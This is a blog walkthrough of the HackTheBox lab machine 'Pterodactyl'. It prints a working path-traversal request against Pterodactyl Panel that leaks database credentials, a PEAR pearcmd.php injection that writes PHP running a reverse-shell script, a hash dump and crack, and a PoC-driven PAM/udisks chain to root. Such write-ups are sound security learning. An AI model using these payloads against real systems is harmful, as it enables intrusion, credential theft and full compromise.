---
title: "Hackthebox Pterodactyl Walkthrough"
description: "Hackthebox Pterodactyl Walkthrough"
date: 2026-11-06 13:11:07 +0530
categories: [Walkthrough]
tags: [hackthebox,Pterodactyl,Walkthrough,Linux]
image :
    path : /assets/img/pterodactyl/banner.png
---

- Pterodactyl is a Linux Hard Level Machine . the panel is vulnerable to CVE-2025-49132 , a path traversal in the locales endpoint that leaks the app key and lets me write a PHP file through PEAR for RCE , i crack a panel user's bcrypt hash from the database , and chain CVE-2025-6018 and CVE-2025-6019 ( PAM / udisks ) to go from that user to root .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- nmap shows SSH and an nginx site that redirects to `pterodactyl.htb` .

```
$ nmap -sC -sV -p- 10.129.221.218 --min-rate=5000 -oN pterodactyl.nmap

22/tcp open  ssh   OpenSSH 9.6
80/tcp open  http  nginx 1.21.5
```

![](/assets/img/pterodactyl/20260208074336.png)

- a vhost fuzz finds `panel.pterodactyl.htb` running Pterodactyl Panel v1.11.10 .

![](/assets/img/pterodactyl/20260208074703.png)

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- that version is vulnerable to CVE-2025-49132 , a path traversal in `/locales/locale.json` via the `locale` and `namespace` parameters . the PoC confirms it and leaks the panel config including the app key and database credentials .

![](/assets/img/pterodactyl/20260208075619.png)

```
http://panel.pterodactyl.htb/locales/locale.json?locale=../../../pterodactyl&namespace=config/database

database : panel   username : pterodactyl   password : PteraPanel
```

- the same traversal lets me reach the PEAR `pearcmd.php` and write a PHP payload into `/tmp` , then include it to execute a reverse shell — the classic LFI-to-RCE via PEAR .

```
?+config-create+/&locale=../../../../../../usr/share/php/PEAR&namespace=pearcmd&<?=system('sh${IFS}/tmp/rev.sh')?>+/tmp/pwn4.php
```

![](/assets/img/pterodactyl/20260208105105.png)

- that lands a shell as `wwwrun` . using the leaked DB creds i read the `users` table and pull the bcrypt hashes .

```
wwwrun@pterodactyl:~> mariadb -h 127.0.0.1 -u pterodactyl -pPteraPanel panel
MariaDB [panel]> SELECT username,password FROM users;
```

- hashcat cracks phileasfogg3's hash , and that password works over SSH .

```
$ hashcat -m 3200 hashes.txt rockyou.txt
...:!QAZ2wsx
$ ssh phileasfogg3@10.129.221.218
phileasfogg3@pterodactyl:~> cat user.txt
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- the box is openSUSE Leap 15.6 with a vulnerable PAM and udisks , which lines up with CVE-2025-6018 and CVE-2025-6019 . first i use CVE-2025-6018 to poison `~/.pam_environment` and reconnect , which gives my SSH session an `allow_active` ( local ) polkit context .

```
$ python3 poc2025-6018.py -i 10.129.221.218 -u phileasfogg3 -k '!QAZ2wsx' -p 22
[✔] Exploit successful! User has allow_active session.
```

- with `allow_active` i run CVE-2025-6019 , which mounts a crafted XFS image through udisks/libblockdev and drops a root-owned SUID bash .

```
phileasfogg3@pterodactyl:~> ./exploit.sh
[+] SUID bash found: /tmp/blockdev.GF2DK3/bash
bash-5.3# whoami
root
bash-5.3# cat /root/root.txt
```

- Pterodactyl done . CVE-2025-49132 path traversal into a PEAR LFI-to-RCE for the foothold , a cracked panel bcrypt hash for SSH , and the CVE-2025-6018 → CVE-2025-6019 PAM/udisks chain for root .

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------
I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
